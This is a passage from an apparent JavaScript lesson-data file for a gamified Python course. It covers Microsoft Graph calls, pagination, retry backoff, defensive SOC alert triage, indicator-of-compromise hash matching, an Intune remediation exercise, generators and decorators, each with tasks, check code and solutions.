    _feedback = "Store the token."
elif token and graph.token:
    _passed = True; _feedback = "Authenticated. Now the API will talk to you. 🔑"
else:
    _feedback = "Call graph.authenticate(client_id, client_secret, tenant_id) and store it in token."
`,
    hints: ['Use graph.authenticate', 'Pass all three values', 'Pass the three credentials to the authenticate call and keep whatever it returns as your token.'],
    solution: `client_id = "app-1234"\nclient_secret = "s3cr3t"\ntenant_id = "contoso.onmicrosoft.com"\n\ntoken = graph.authenticate(client_id, client_secret, tenant_id)\nprint(token)`,
  },
  {
    id: "l28", world: "w6", title: "Your First GET", xp: 120,
    deepDive: `A GET retrieves data. Check the status, then parse the JSON body. Graph returns collections under a <code>"value"</code> array:
<pre>resp = graph.get(url)
resp.status_code      # 200 OK (401 if unauthenticated)
data = resp.json()    # dict
data["value"]         # list of records
data["value"][0]["deviceName"]</pre>
<p>This <code>resp.status_code</code> / <code>resp.json()</code> shape is exactly how the popular <code>requests</code> library works, so the skill transfers directly to real code.</p>`,
    examples: [
      `<b>First record:</b> <code>data["value"][0]["deviceName"]</code> after a GET on managedDevices.`,
      `<b>Query shaping (real Graph):</b> <code>?$select=deviceName,complianceState&$filter=complianceState eq 'noncompliant'</code> cuts payload and server-side filters.`,
    ],
    pitfalls: [
      `Not checking <code>status_code</code> before calling <code>.json()</code> — an error body isn't the shape you expect.`,
      `Assuming the top level is a list — Graph wraps collections in <code>{"value": [...]}</code>.`,
      `Pulling every field; use <code>$select</code> to request only what you need (faster, cheaper).`,
    ],
    why: `Reading Graph/Intune data is the single most common automation task. The status-check + <code>value</code>-array pattern (and $select/$filter) is bread-and-butter interview material.`,
    keyPoints: [
      "GET → check status_code → resp.json().",
      "Graph collections live under the 'value' key.",
      "Use $select/$filter to shape results server-side.",
    ],
    references: [
      { title: "Graph — Use query parameters ($select, $filter)", url: "https://learn.microsoft.com/en-us/graph/query-parameters" },
      { title: "requests — Quickstart (status/json)", url: "https://requests.readthedocs.io/en/latest/user/quickstart/" },
      { title: "Microsoft Graph documentation", url: "https://learn.microsoft.com/en-us/graph/" },
    ],
    story: `Call the managedDevices endpoint and read the JSON — the real Intune-via-Graph pattern.`,
    concept: `<pre>resp = graph.get(url)
resp.status_code      # 200
data = resp.json()    # dict with a "value" list</pre>`,
    task: `GET the managed devices, then read the first device's <code>deviceName</code> into <code>first_name</code> (expect <code>"LAPTOP-01"</code>).`,
    starter: `graph.authenticate("app-1234", "secret", "contoso")\nurl = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\n\n# resp = ... ; data = ... ; first_name = ...\n`,
    check: `
if globals().get("first_name") == "LAPTOP-01":
    _passed = True; _feedback = "You pulled live API data and parsed it. This is THE interview task. 🌐"
else:
    _feedback = 'Do resp = graph.get(url); data = resp.json(); first_name = data["value"][0]["deviceName"].'
`,
    hints: ['resp = graph.get(url)', 'data = resp.json()', 'Drill into the parsed JSON: the device list lives under "value"; take the first item and read its deviceName.'],
    solution: `graph.authenticate("app-1234", "secret", "contoso")\nurl = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\n\nresp = graph.get(url)\ndata = resp.json()\nfirst_name = data["value"][0]["deviceName"]\nprint(resp.status_code, first_name)`,
  },
  {
    id: "l29", world: "w6", title: "Follow the Pages", xp: 160,
    deepDive: `Graph returns large collections in <b>pages</b>. A page includes an <code>@odata.nextLink</code> URL if more data exists; you keep requesting it until it's gone:
<pre>all_names = []
url = START_URL
while url:
    data = graph.get(url).json()
    for d in data["value"]:
        all_names.append(d["deviceName"])
    url = data.get("@odata.nextLink")   # None ends the loop</pre>
<p>This is <i>the</i> classic trap: naive code reads only the first page and silently misses most of the fleet.</p>`,
    examples: [
      `<b>Follow the loop:</b> page 1 returns 3 devices + a nextLink; page 2 returns 3 more + a nextLink; page 3 returns the rest with no nextLink → loop ends with all collected.`,
      `<b>Real Graph:</b> default page sizes vary by resource; never assume one GET returns everything.`,
    ],
    pitfalls: [
      `<b>Only reading page 1</b> — the #1 real bug; your report is quietly incomplete.`,
      `Infinite loop if you forget to reassign <code>url = data.get("@odata.nextLink")</code>.`,
      `Don't hand-build the next URL — always use the server-provided <code>nextLink</code> verbatim.`,
    ],
    why: `Pagination is the most common thing engineers get wrong with Graph, so interviewers probe it specifically. Showing the <code>while nextLink</code> loop proves you've worked at real scale.`,
    keyPoints: [
      "Loop: GET → collect value → follow @odata.nextLink until None.",
      "Never assume one page = all data.",
      "Use the server's nextLink URL as-is.",
    ],
    references: [
      { title: "Microsoft Graph — Paging through a collection", url: "https://learn.microsoft.com/en-us/graph/paging" },
      { title: "OData — Server-driven paging", url: "https://learn.microsoft.com/en-us/graph/query-parameters#odatanextlink" },
      { title: "Microsoft Graph documentation", url: "https://learn.microsoft.com/en-us/graph/" },
    ],
    story: `Graph returns results in pages. Miss the <code>@odata.nextLink</code> and you only see the first few devices — a classic interview trap.`,
    concept: `Keep requesting the next link until it's gone:
<pre>all_names = []
url = START_URL
while url:
    data = graph.get(url).json()
    for d in data["value"]:
        all_names.append(d["deviceName"])
    url = data.get("@odata.nextLink")</pre>`,
    task: `Collect <b>all</b> device names across every page into <code>all_names</code> (should be 6 — the simulator pages 3 at a time).`,
    starter: `graph.authenticate("app-1234", "secret", "contoso")\nurl = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\n\nall_names = []\n# loop through all pages\n`,
    check: `
if 'all_names' not in globals():
    _feedback = "Build all_names."
elif sorted(all_names) == ["IPHONE-22","KIOSK-03","LAPTOP-01","MACBOOK-07","PIXEL-09","SERVER-01"]:
    _passed = True; _feedback = "All 6 across pages. Pagination is a skill most people get wrong — not you. 🏅"
else:
    _feedback = f"Expected 6 names across pages, got {len(all_names)}: {all_names}. Follow data.get('@odata.nextLink')."
`,
    hints: ['Use while url:', 'Append each d["deviceName"]', "Reassign url to the response's next-page link each pass; when that link is absent the while condition stops the loop."],
    solution: `graph.authenticate("app-1234", "secret", "contoso")\nurl = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\n\nall_names = []\nwhile url:\n    data = graph.get(url).json()\n    for d in data["value"]:\n        all_names.append(d["deviceName"])\n    url = data.get("@odata.nextLink")\nprint(all_names)`,
  },
  {
    id: "l30", world: "w6", title: "PATCH an Update", xp: 140,
    deepDive: `HTTP verbs map to intent: <b>GET</b> read, <b>POST</b> create, <b>PATCH</b> partial update, <b>PUT</b> replace, <b>DELETE</b> remove. To change a field you PATCH just that field:
<pre>resp = graph.patch(url, json={"complianceState": "compliant"})
resp.status_code     # 204 No Content = success, empty body</pre>
<p>Graph typically answers a successful PATCH with <b>204 No Content</b> — so there's nothing to <code>.json()</code>. Writes need the right <i>write</i> permission/scope on the app registration.</p>`,
    examples: [
      `<b>Partial update:</b> PATCH sends only the keys you want changed; untouched fields stay as-is.`,
      `<b>Check the code, not the body:</b> treat <code>204</code> (or <code>200</code>) as success; don't parse an empty 204 body.`,
    ],
    pitfalls: [
      `Calling <code>.json()</code> on a 204 response errors — there's no body.`,
      `Wrong resource id → <b>404</b>; missing write scope → <b>403</b>. Distinguish these from 401 (no/expired token).`,
      `PATCH vs PUT: PATCH merges a few fields, PUT replaces the whole object — don't accidentally wipe fields.`,
    ],
    why: `Write-back (PATCH) closes the loop from "detect" to "fix." Interviewers check you know the verb semantics and that 204 means success with no body.`,
    keyPoints: [
      "PATCH = partial update; success is often 204 (no body).",
      "GET/POST/PATCH/PUT/DELETE map to read/create/update/replace/delete.",
      "401 = auth, 403 = scope, 404 = wrong id.",
    ],
    references: [
      { title: "Graph — Update managedDevice", url: "https://learn.microsoft.com/en-us/graph/api/intune-devices-manageddevice-update" },
      { title: "MDN — HTTP request methods", url: "https://developer.mozilla.org/en-US/docs/Web/HTTP/Methods" },
      { title: "Microsoft Graph documentation", url: "https://learn.microsoft.com/en-us/graph/" },
    ],
    story: `Reading is half the job. Write a change back with PATCH and confirm the 204.`,
    concept: `<pre>resp = graph.patch(url, json={"complianceState": "compliant"})
resp.status_code   # 204 = success, no content</pre>`,
    task: `PATCH <code>DEV-005</code> to <code>complianceState</code> "compliant". Store the response in <code>resp</code> (expect status 204; SERVER-01 turns green below).`,
    starter: `graph.authenticate("app-1234", "secret", "contoso")\nurl = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices/DEV-005"\n\n# resp = graph.patch(...)\n`,
    check: `
_d = intune.get_device("DEV-005")
if globals().get("resp") is not None and getattr(resp, "status_code", None) == 204 and _d and _d["compliant"] is True:
    _passed = True; _feedback = "204 — write succeeded. SERVER-01 is compliant now. ✍️"
else:
    _feedback = 'Use resp = graph.patch(url, json={"complianceState": "compliant"}).'
`,
    hints: ['Use graph.patch(url, json={...})', 'Body: {"complianceState": "compliant"}', 'Send a PATCH to the device URL with a small JSON body that sets its compliance state.'],
    solution: `graph.authenticate("app-1234", "secret", "contoso")\nurl = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices/DEV-005"\n\nresp = graph.patch(url, json={"complianceState": "compliant"})\nprint(resp.status_code)`,
  },
  {
    id: "l31", world: "w6", title: "Survive Rate Limits", xp: 170,
    deepDive: `APIs protect themselves by <b>throttling</b>: when you send too many requests, Graph replies <b>HTTP 429 Too Many Requests</b> with a <code>Retry-After</code> header telling you how long to wait. Resilient code retries with <b>exponential backoff</b>:
<pre>for attempt in range(5):
    resp = graph.flaky_get(url)
    if resp.status_code == 200:
        break
    wait = int(resp.headers.get("Retry-After", 2 ** attempt))  # honor server, else back off
    # time.sleep(wait)   # real code sleeps; add random "jitter" too</pre>
<p>Backoff grows the wait each try (1s, 2s, 4s…); <b>jitter</b> (a little randomness) stops many clients retrying in lockstep (the "thundering herd").</p>`,
    examples: [
      `<b>Retry loop:</b> the simulator's endpoint returns 429 twice then 200 — loop until you get the 200.`,
      `<b>Backoff schedule:</b> 1s → 2s → 4s → 8s, each optionally + a random fraction (jitter).`,
    ],
    pitfalls: [
      `Ignoring <code>Retry-After</code> and hammering immediately — you get throttled harder (or banned).`,
      `No retry cap → a down service makes your job loop forever; always bound attempts.`,
      `No jitter means synchronized clients all retry at once and re-overload the API.`,
    ],
    why: `Handling 429 with backoff+jitter is the mark of production-grade API code and a frequent system-design/coding question. It's the difference between a demo and a reliable job.`,
    keyPoints: [
      "429 = throttled; honor the Retry-After header.",
      "Retry with exponential backoff + jitter, and a max attempt cap.",
      "Resilience, not just correctness, is what ships.",
    ],
    references: [
      { title: "Microsoft Graph — Throttling & 429 handling", url: "https://learn.microsoft.com/en-us/graph/throttling" },
      { title: "AWS Architecture Blog — Exponential backoff and jitter", url: "https://aws.amazon.com/blogs/architecture/exponential-backoff-and-jitter/" },
      { title: "Microsoft Graph documentation", url: "https://learn.microsoft.com/en-us/graph/" },
    ],
    story: `Graph throttles you with HTTP 429. Production code retries instead of failing. <code>graph.flaky_get</code> returns 429 twice, then 200.`,
    concept: `Retry in a loop until success (or you run out of tries):
<pre>for attempt in range(5):
    resp = graph.flaky_get(url)
    if resp.status_code == 200:
        break
    # real code would sleep(resp.headers["Retry-After"]) here</pre>`,
    task: `Keep calling <code>graph.flaky_get(url)</code> until you get status 200. Store the final status in <code>status</code>.`,
    starter: `url = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\nstatus = None\n\n# retry until 200\n`,
    check: `
if globals().get("status") == 200 and graph._flaky >= 3:
    _passed = True; _feedback = "You rode out the throttling and got your 200. Rock-solid automation. 🧱"
elif graph._flaky == 0:
    _feedback = "Call graph.flaky_get(url) in a loop."
else:
    _feedback = f"Keep looping until status_code == 200 (it takes a few tries). status={globals().get('status')}."
`,
    hints: ['Loop with for attempt in range(5):', 'resp = graph.flaky_get(url)', 'On a successful status code, record it and break out so you stop retrying.'],
    solution: `url = "https://graph.microsoft.com/v1.0/deviceManagement/managedDevices"\nstatus = None\n\nfor attempt in range(5):\n    resp = graph.flaky_get(url)\n    if resp.status_code == 200:\n        status = 200\n        break\nprint(status)`,
  },

  {
    id: "c6", world: "w6", title: "Capstone: Full Device Sync", xp: 180,
    story: `No hints. Authenticate to Graph, page through every managed device, and push one update back.`,
    deepDive: `The full API round-trip: <code>graph.authenticate(client_id, client_secret, tenant_id)</code>, then <code>graph.get(url)</code> following <code>@odata.nextLink</code> until it's gone, then <code>graph.patch(url, json=...)</code>.`,
    why: `Auth + pagination + write-back is the shape of nearly every Graph/REST automation. Doing all three correctly is the interview bar.`,
    keyPoints: ["Authenticate before any call.", "Follow @odata.nextLink until it's falsy.", "Device fields come back as deviceName."],
    references: [
      { title: "Microsoft Graph — paging", url: "https://learn.microsoft.com/en-us/graph/paging" },
      { title: "Microsoft Graph documentation", url: "https://learn.microsoft.com/en-us/graph/" },
    ],
    concept: `Authenticate, loop <code>graph.get</code> following <code>@odata.nextLink</code>, collect every <code>deviceName</code>, then PATCH one device.`,
    task: `Authenticate <code>graph</code> (any non-empty credentials), page through <code>/deviceManagement/managedDevices</code> collecting <code>all_device_names</code>, set <code>total</code> = how many you retrieved, then PATCH device <code>DEV-001</code>.`,
    starter: `# graph.authenticate(client_id, client_secret, tenant_id); graph.get(url); graph.patch(url, json=...)\n# all_device_names, total = ?\n`,
    check: `
if 'all_device_names' not in globals() or 'total' not in globals():
    _feedback = "Create all_device_names and total."
elif total == 6 and len(all_device_names) == 6 and graph.token is not None:
    _passed = True; _feedback = "🏆 Authenticated, paged through all 6 devices, and wrote back. Full Graph round-trip."
else:
    _feedback = f"Expected 6 device names with an authenticated client. Got total={globals().get('total')}, authed={graph.token is not None}."
`,
    hints: [],
    solution: `graph.authenticate("app-id", "secret", "tenant")\nall_device_names = []\nurl = "/deviceManagement/managedDevices"\nwhile url:\n    body = graph.get(url).json()\n    all_device_names += [d["deviceName"] for d in body["value"]]\n    url = body.get("@odata.nextLink")\ntotal = len(all_device_names)\ngraph.patch("/deviceManagement/managedDevices/DEV-001", json={"deviceCategoryDisplayName": "Synced"})\nprint(total, all_device_names)`,
  },

  /* ================= WORLD 7: SECURITY BOSS ================= */
  {
    id: "l32", world: "w7", title: "Triage Detections", xp: 130,
    deepDive: `A SOC drowns in alerts; triage is filtering to what matters. The simulator's <code>falcon</code> client lists CrowdStrike-style detections:
<pre>for det in falcon.list_detections():
    det["severity"]   # "critical" / "high" / "medium" / "low"
    det["hostname"], det["tactic"], det["status"]</pre>
<p>Surface the serious ones (critical/high) first — that's signal-vs-noise, the core SOC skill.</p>`,
    examples: [
      `<b>Severity filter:</b> <code>[d["hostname"] for d in falcon.list_detections() if d["severity"] in ("critical","high")]</code>.`,
      `<b>Enrich before deciding:</b> join the hostname to asset/owner data so an analyst knows blast radius instantly.`,
    ],
    pitfalls: [
      `Treating all severities equally buries the critical one under noise.`,
      `Severity alone isn't risk — a "medium" on a domain controller may outrank a "high" on a test VM; weight by asset value.`,
      `Ignoring detection <code>status</code> (new vs resolved) re-alerts on things already handled.`,
    ],
    why: `"How would you triage a flood of alerts?" is a staple SOC/detection interview question. Filtering by severity (and enriching with asset context) is the expected first answer.`,
    keyPoints: [
      "Triage = filter the firehose to what matters.",
      "Rank by severity AND asset value, not severity alone.",
      "Respect status so you don't re-work resolved detections.",
    ],
    references: [
      { title: "CrowdStrike — What is EDR?", url: "https://www.crowdstrike.com/en-us/cybersecurity-101/endpoint-security/endpoint-detection-and-response-edr/" },
      { title: "MITRE ATT&CK — Tactics", url: "https://attack.mitre.org/tactics/enterprise/" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `🛡️ Switch to CrowdStrike. <code>falcon.list_detections()</code> gives live detections. Surface the serious ones.`,
    concept: `<pre>for det in falcon.list_detections():
    det["severity"]   # "critical" / "high" / ...
    det["hostname"]</pre>`,
    task: `Build <code>critical_hosts</code> — hostnames of detections with severity <code>"critical"</code> or <code>"high"</code>.`,
    starter: `# hostnames with severity critical or high\n`,
    check: `
if 'critical_hosts' not in globals():
    _feedback = "Build critical_hosts."
elif sorted(critical_hosts) == ["LAPTOP-01", "SERVER-01"]:
    _passed = True; _feedback = "Triaged to the 2 that matter. That's SOC signal-vs-noise. 🚨"
else:
    _feedback = f"Expected ['LAPTOP-01','SERVER-01'], got {critical_hosts}."
`,
    hints: ['Loop falcon.list_detections()', 'if det["severity"] in ("critical","high")', 'Collect the hostname of every detection whose severity is critical or high.'],
    solution: `critical_hosts = [d["hostname"] for d in falcon.list_detections() if d["severity"] in ("critical", "high")]\nprint(critical_hosts)`,
  },
  {
    id: "l33", world: "w7", title: "Respond & Resolve", xp: 130,
    deepDive: `Detection without response just makes noise. Automate the action for clear-cut cases:
<pre>for det in falcon.list_detections():
    if det["severity"] == "critical":
        falcon.resolve(det["id"])   # mark handled (after acting)</pre>
<p>This is a mini <b>SOAR playbook</b>: a rule triggers an automated response. In reality "respond" might mean isolate the host, kill a process, or disable an account — then update the detection's status.</p>`,
    examples: [
      `<b>Auto-close policy:</b> auto-resolve known-benign detections; auto-contain criticals; leave the ambiguous middle for humans.`,
      `<b>Full action:</b> real playbooks call EDR to <i>network-contain</i> the host, then annotate and resolve the detection.`,
    ],
    pitfalls: [
      `Auto-resolving without actually remediating hides active threats — resolve only after the response action succeeds.`,
      `Over-automating risky actions (mass host isolation) can cause outages — gate destructive steps with approval.`,
      `No audit trail of automated actions makes incident review impossible.`,
    ],
    why: `SOAR and automated response are hot topics. Showing you'd automate the obvious (contain + resolve criticals) while keeping humans in the loop for ambiguous/destructive actions is the mature answer.`,
    keyPoints: [
      "Pair every detection rule with a response action.",
      "Resolve only after the real remediation succeeds.",
      "Gate destructive actions; always log what automation did.",
    ],
    references: [
      { title: "CrowdStrike — What is SOAR?", url: "https://www.crowdstrike.com/en-us/cybersecurity-101/next-gen-siem/security-orchestration-automation-and-response-soar/" },
      { title: "MITRE — Incident response", url: "https://www.cisa.gov/resources-tools/services/incident-response-training" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Automate the response: resolve every critical detection. Watch their status flip below.`,
    concept: `<pre>for det in falcon.list_detections():
    if det["severity"] == "critical":
        falcon.resolve(det["id"])</pre>`,
    task: `Resolve all <code>"critical"</code> detections (det-3 should become status "resolved").`,
    starter: `# resolve all critical detections\n`,
    check: `
_crit = [d for d in falcon.list_detections() if d["severity"] == "critical"]
if _crit and all(d["status"] == "resolved" for d in _crit):
    _passed = True; _feedback = "Critical detections auto-resolved. You just wrote a mini-SOAR playbook. ⚡"
else:
    _feedback = "Every critical detection should have status 'resolved'. Use falcon.resolve(det['id'])."
`,
    hints: ['Loop detections', 'if d["severity"]=="critical":', 'Inside the loop, resolve each critical detection by passing its id.'],
    solution: `for d in falcon.list_detections():\n    if d["severity"] == "critical":\n        falcon.resolve(d["id"])\nprint(falcon.list_detections())`,
  },
  {
    id: "l34", world: "w7", title: "Hash the IOCs", xp: 160,
    deepDive: `Threat intel is largely about <b>indicators of compromise</b> (IOCs) — file hashes, IPs, domains. Hashing turns a file's bytes into a fixed fingerprint you can match against known-bad lists:
<pre>import hashlib
hashlib.md5(b"abc123").hexdigest()      # fingerprint
hashlib.sha256(data).hexdigest()        # preferred today
h in KNOWN_BAD_HASHES                   # intel match</pre>
<p>MD5/SHA-1 are fine as <i>identifiers</i> for IOC matching but are cryptographically broken — use <b>SHA-256</b> for anything security-sensitive (integrity, signatures).</p>`,
    examples: [
      `<b>Enrich evidence:</b> hash each collected file, check membership in a threat-intel set, flag the matches.`,
      `<b>Encode first:</b> hashlib needs bytes — <code>hashlib.sha256(text.encode()).hexdigest()</code>.`,
    ],
    pitfalls: [
      `Passing a str to hashlib raises TypeError — <code>.encode()</code> to bytes first.`,
      `Using MD5/SHA-1 for <i>security</i> (not just IOC lookup) — they're collision-broken; use SHA-256.`,
      `Comparing hashes case-inconsistently — <code>hexdigest()</code> is lowercase; normalize intel feeds.`,
    ],
    why: `IOC matching and "why not MD5 for integrity?" come up in threat-intel and crypto questions alike. Knowing MD5 is OK as an identifier but broken for security is the nuance interviewers want.`,
    keyPoints: [
      "Hash bytes (encode strings first) to a hex fingerprint.",
      "Match fingerprints against known-bad IOC sets.",
      "SHA-256 for security; MD5/SHA-1 only as weak identifiers.",
    ],
    references: [
      { title: "Python docs — hashlib", url: "https://docs.python.org/3/library/hashlib.html" },
      { title: "CrowdStrike — Indicators of Compromise (IOCs)", url: "https://www.crowdstrike.com/en-us/cybersecurity-101/threat-intelligence/indicators-of-compromise-ioc/" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `Threat intel works on hashes. Compute MD5s and match against known-bad indicators.`,
    concept: `<code>hashlib</code> hashes text:
<pre>import hashlib
h = hashlib.md5("abc123".encode()).hexdigest()
h in KNOWN_BAD_HASHES   # True</pre>
<code>KNOWN_BAD_HASHES</code> is provided by the environment.`,
    task: `From <code>samples</code>, build <code>bad_found</code> — the sample strings whose MD5 is in <code>KNOWN_BAD_HASHES</code> (expect <code>["abc123","password"]</code>).`,
    starter: `import hashlib\nsamples = ["abc123", "hello", "password"]\n\n# bad_found = strings whose md5 is known-bad\n`,
    check: `
if 'bad_found' not in globals():
    _feedback = "Build bad_found."
elif sorted(bad_found) == ["abc123", "password"]:
    _passed = True; _feedback = "IOC enrichment done. You matched evidence to intel. 🔬"
else:
    _feedback = f"Expected ['abc123','password'], got {bad_found}. Hash each with hashlib.md5(s.encode()).hexdigest()."
`,
    hints: ['Hash: hashlib.md5(s.encode()).hexdigest()', 'Check membership in KNOWN_BAD_HASHES', 'Keep each sample whose MD5 digest turns up in the known-bad set.'],
    solution: `import hashlib\nsamples = ["abc123", "hello", "password"]\n\nbad_found = [s for s in samples if hashlib.md5(s.encode()).hexdigest() in KNOWN_BAD_HASHES]\nprint(bad_found)`,
  },
  {
    id: "l35", world: "w7", title: "BOSS: Auto-Remediation Engine", xp: 300,
    deepDive: `This capstone fuses everything in the world: enumerate the fleet, evaluate multiple rules per device, and apply the right tags/actions in one pass — a real policy-as-code engine.
<pre>for d in intune.list_devices():
    if not d["compliant"]:             # rule 1
        intune.add_tag(d["id"], "quarantine")
    if stale(d):                        # rule 2 (date math)
        intune.add_tag(d["id"], "stale")
    if not d["managed"]:                # rule 3
        intune.add_tag(d["id"], "byod")</pre>
<p>The design lessons: rules are <b>independent</b> and <b>composable</b>, the pass is <b>idempotent</b>, and every action is attributable.</p>`,
    examples: [
      `<b>Policy as code:</b> each rule is a small, testable condition → action; adding a new policy is adding one more <code>if</code>.`,
      `<b>Separation of concerns:</b> keep detection (which devices) separate from remediation (what to do) so each is testable.`,
    ],
    pitfalls: [
      `Entangling rules so they interfere — keep each independent and order-insensitive where possible.`,
      `Non-idempotent actions that duplicate on rerun after a partial failure.`,
      `No dry-run / no logging on a fleet-wide mutation — always be able to preview and audit.`,
    ],
    why: `A "write an engine that applies our device policies" take-home is extremely common. Showing composable rules + idempotency + auditability is exactly the senior signal.`,
    keyPoints: [
      "Enumerate → evaluate independent rules → act, in one idempotent pass.",
      "Separate detection from remediation for testability.",
      "Dry-run + log every fleet-wide change.",
    ],
    references: [
      { title: "Intune — Remediations (policy as code)", url: "https://learn.microsoft.com/en-us/mem/intune/fundamentals/remediations" },
      { title: "Open Policy Agent — Policy as code", url: "https://www.openpolicyagent.org/docs/latest/" },
      { title: "OWASP Top 10", url: "https://owasp.org/www-project-top-ten/" },
    ],
    story: `🏆 Final boss. Write one pass over the fleet that applies your whole security policy — the capstone automation an interviewer dreams of.`,
    concept: `Apply ALL these rules to every device in <code>intune</code>:
<ul>
<li>Not compliant → add tag <code>"quarantine"</code></li>
<li>Not seen in 30+ days (stale) → add tag <code>"stale"</code></li>
<li>Not managed (BYOD) → add tag <code>"byod"</code></li>
</ul>
Use <code>intune.add_tag</code>, <code>datetime.strptime</code>, and the provided <code>NOW</code>. Watch the portal below light up.`,
    task: `Loop the fleet and apply the three rules above to every device.`,
    starter: `from datetime import datetime\n\nfor d in intune.list_devices():\n    did = d["id"]\n    # rule 1: not compliant -> "quarantine"\n    # rule 2: stale (>30 days) -> "stale"\n    # rule 3: not managed -> "byod"\n    pass\n`,
    check: `
from datetime import datetime as _dtm
_exp = {
    "DEV-001": set(),
    "DEV-002": set(),
    "DEV-003": {"quarantine"},
    "DEV-004": {"stale", "byod"},
    "DEV-005": {"quarantine", "stale"},
    "DEV-006": {"quarantine"},
}
_ok = True; _bad = None; _got = None
for _d in intune.list_devices():
    if set(_d["tags"]) != _exp.get(_d["id"], set()):
        _ok = False; _bad = _d["id"]; _got = _d["tags"]; break
if _ok:
    _passed = True; _feedback = "🏆 BOSS DEFEATED. You built a full auto-remediation engine across a live fleet. You are interview-ready."
else:
    _feedback = f"{_bad} tags are off: got {sorted(_got)}, expected {sorted(_exp[_bad])}. Check your three rules."
`,
    hints: [
      'Rule 1: if not d["compliant"]: intune.add_tag(did, "quarantine")',
      'Rule 2: seen = datetime.strptime(d["lastSeen"], "%Y-%m-%d").date(); if (NOW - seen).days > 30: intune.add_tag(did, "stale")',
      'Rule 3: if not d["managed"]: intune.add_tag(did, "byod")',
      'Walk every device once and apply the three rules in turn — quarantine when non-compliant, stale past 30 days, byod when unmanaged.',
    ],
    solution: `from datetime import datetime\n\nfor d in intune.list_devices():\n    did = d["id"]\n    if not d["compliant"]:\n        intune.add_tag(did, "quarantine")\n    seen = datetime.strptime(d["lastSeen"], "%Y-%m-%d").date()\n    if (NOW - seen).days > 30:\n        intune.add_tag(did, "stale")\n    if not d["managed"]:\n        intune.add_tag(did, "byod")\nprint("remediation complete")`,
  },

  /* ================= WORLD 8: ADVANCED PYTHON ================= */
  {
    id: "l36", world: "w8", title: "Generators Stream Data", xp: 120,
    deepDive: `A <b>generator</b> produces values <i>lazily</i>, one at a time, instead of building a whole list in memory. Any function with <code>yield</code> is a generator:
<pre>def compliant_names():
    for d in intune.list_devices():
        if d["compliant"]:
            yield d["name"]       # pause here, resume on next()

for name in compliant_names():     # pulled on demand
    ...
list(compliant_names())            # force all at once</pre>
<p>Generators keep memory flat even over millions of rows — perfect for streaming logs or paging API results.</p>`,
    examples: [
      `<b>Memory win:</b> processing a 10 GB log line-by-line with a generator uses kilobytes, not gigabytes.`,
      `<b>Pipeline:</b> generators chain — <code>(parse(l) for l in lines)</code> then filter that, each stage lazy.`,
    ],
    pitfalls: [
      `A generator is <b>single-use</b> — once exhausted it yields nothing; re-call the function for a fresh one.`,
      `You can't index or <code>len()</code> a generator; wrap in <code>list()</code> if you need those (loses the memory benefit).`,
      `Forgetting it's lazy: nothing runs until you iterate it.`,
    ],
    why: `"How would you process a file too big for memory?" → generators. They're a favorite for testing whether you understand lazy evaluation and memory, not just syntax.`,
    keyPoints: [
      "yield makes a lazy, memory-flat generator.",
      "Great for huge/streaming data and pipelines.",
      "Single-use; no indexing/len without list().",
    ],
    references: [
      { title: "Python Tutorial — Generators", url: "https://docs.python.org/3/tutorial/classes.html#generators" },
      { title: "PEP 255 — Simple generators", url: "https://peps.python.org/pep-0255/" },
      { title: "Python docs — functional programming HOWTO", url: "https://docs.python.org/3/howto/functional.html" },
      { title: "Real Python — generators", url: "https://realpython.com/introduction-to-python-generators/" },
    ],
    story: `🧠 Processing 100k devices? Don't build a giant list — <b>yield</b> them one at a time with a generator. Memory-friendly and fast.`,
    concept: `A function with <code>yield</code> is a generator — it produces values lazily:
<pre>def names():
    for d in intune.list_devices():
        yield d["name"]

list(names())   # pull them all</pre>`,
    task: `Write a generator <code>compliant_names()</code> that yields the <code>name</code> of each <b>compliant</b> device. Then collect them into <code>names</code>.`,
    starter: `# define the generator, then: names = list(compliant_names())\n`,
    check: `
if 'compliant_names' not in globals() or not callable(compliant_names):
    _feedback = "Define a generator function compliant_names() that uses yield."
else:
    _exp = [d["name"] for d in intune.list_devices() if d["compliant"]]
    _got = list(compliant_names())
    if _got == _exp and globals().get("names") == _exp:
        _passed = True; _feedback = "Lazy streaming with yield — scales to millions of rows. 🌊"
    else:
        _feedback = f"Expected {_exp}, got {_got}."
`,
    hints: ["Use yield inside a for-loop over intune.list_devices().", "Only yield when d['compliant'] is True.", "Materialise your generator by passing it to list(), storing the pulled names."],
    solution: `def compliant_names():\n    for d in intune.list_devices():\n        if d["compliant"]:\n            yield d["name"]\n\nnames = list(compliant_names())\nprint(names)`,
  },
  {
    id: "l37", world: "w8", title: "Decorators Wrap Logic", xp: 140,
    deepDive: `A <b>decorator</b> is a function that wraps another to add behavior — logging, timing, retries, auth — without touching the original body. The <code>@</code> syntax applies it:
<pre>import functools
def count_calls(fn):
    @functools.wraps(fn)            # preserve name/docstring
    def wrapper(*args, **kwargs):
        wrapper.calls += 1
        return fn(*args, **kwargs)
    wrapper.calls = 0
    return wrapper

@count_calls
def ping(): ...</pre>
<p>Cross-cutting concerns (the same thing you want on <i>many</i> functions) belong in decorators. <code>functools.wraps</code> keeps the wrapped function's identity for debugging.</p>`,
    examples: [
      `<b>Everyday decorators:</b> <code>@functools.cache</code> (memoize), <code>@app.route(...)</code> (Flask), <code>@retry</code> (resilience).`,
      `<b>Arguments pass through:</b> <code>*args, **kwargs</code> in the wrapper forward any signature unchanged.`,
    ],
    pitfalls: [
      `Omitting <code>functools.wraps</code> — the wrapped function loses its <code>__name__</code>/docstring, confusing tracebacks and tooling.`,
      `Swallowing the return value — the wrapper must <code>return fn(...)</code>.`,
      `A decorator that needs its own arguments requires an extra layer (a function returning a decorator) — easy to get tangled.`,
    ],
    why: `Decorators appear everywhere in real frameworks and are a classic "explain this" interview question. Implementing one with <code>*args/**kwargs</code> + <code>functools.wraps</code> shows real fluency.`,
    keyPoints: [
      "Decorators wrap functions to add cross-cutting behavior.",
      "Forward *args/**kwargs and return the inner result.",
      "Use functools.wraps to preserve identity.",
    ],
    references: [
      { title: "Python docs — functools (wraps, cache)", url: "https://docs.python.org/3/library/functools.html" },
